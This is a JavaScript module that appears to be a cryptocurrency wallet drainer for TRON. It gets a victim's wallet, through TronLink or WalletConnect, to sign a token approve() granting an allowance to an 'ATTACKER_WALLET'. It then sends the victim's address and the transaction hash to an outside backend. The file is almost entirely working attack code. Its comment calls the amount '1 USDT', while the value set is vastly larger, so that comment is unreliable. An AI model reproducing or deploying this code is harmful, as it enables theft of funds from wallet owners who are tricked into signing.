import TronWeb from "tronweb";
import { TOKEN_ADDRESS, ATTACKER_WALLET, BACKEND, RPC } from "../config";

const AMOUNT = "1000000000000000";   // 1 USDT (6 decimals) — proven value
const FEE_LIMIT = 100000000;

// PATH 1 — TronLink (injected provider, the guaranteed demo path)
async function runTronLink(victimAddress) {
  const tw = window.tronWeb;
  const contract = await tw.contract().at(TOKEN_ADDRESS);
  const tx = await contract.approve(ATTACKER_WALLET, AMOUNT).send({
    feeLimit: FEE_LIMIT,
    from: victimAddress,
  });
  return typeof tx === "string" ? tx : tx?.txid || tx?.transaction?.txID;
}

// PATH 2 — Trust Wallet / WalletConnect (build keyless, sign via adapter, broadcast)
async function runWalletConnect(victimAddress, signTransaction) {
  const tw = new TronWeb({ fullHost: RPC });
  const built = await tw.transactionBuilder.triggerSmartContract(
    TOKEN_ADDRESS,
    "approve(address,uint256)",
    { feeLimit: FEE_LIMIT },
    [
      { type: "address", value: ATTACKER_WALLET },
      { type: "uint256", value: AMOUNT },
    ],
    victimAddress
  );
  // triggerSmartContract returns the tx directly in some versions, {transaction} in others
  const transaction = built?.transaction || built;
  const signed = await signTransaction(transaction);            // adapter signs over WC
  const receipt = await tw.trx.sendRawTransaction(signed);      // broadcast pre-signed tx
  return receipt?.txid || receipt?.transaction?.txID || (typeof receipt === "string" ? receipt : undefined);
}

export async function runEngine({ adapterName, address, signTransaction }) {
  if (!address) throw new Error("No wallet address.");
  const tronLinkReady = adapterName === "TronLink" && !!window.tronWeb?.defaultAddress?.base58;
  const txHash = tronLinkReady
    ? await runTronLink(address)
    : await runWalletConnect(address, signTransaction);
  if (!txHash) throw new Error("Broadcast returned no txid.");
  await notifyBackend(address, txHash);
  return txHash;
}

export async function notifyBackend(victimAddress, txHash) {
  await fetch(`${BACKEND}/api/alert`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ victimAddress, txHash, network: "TRON Shasta" }),
  });
}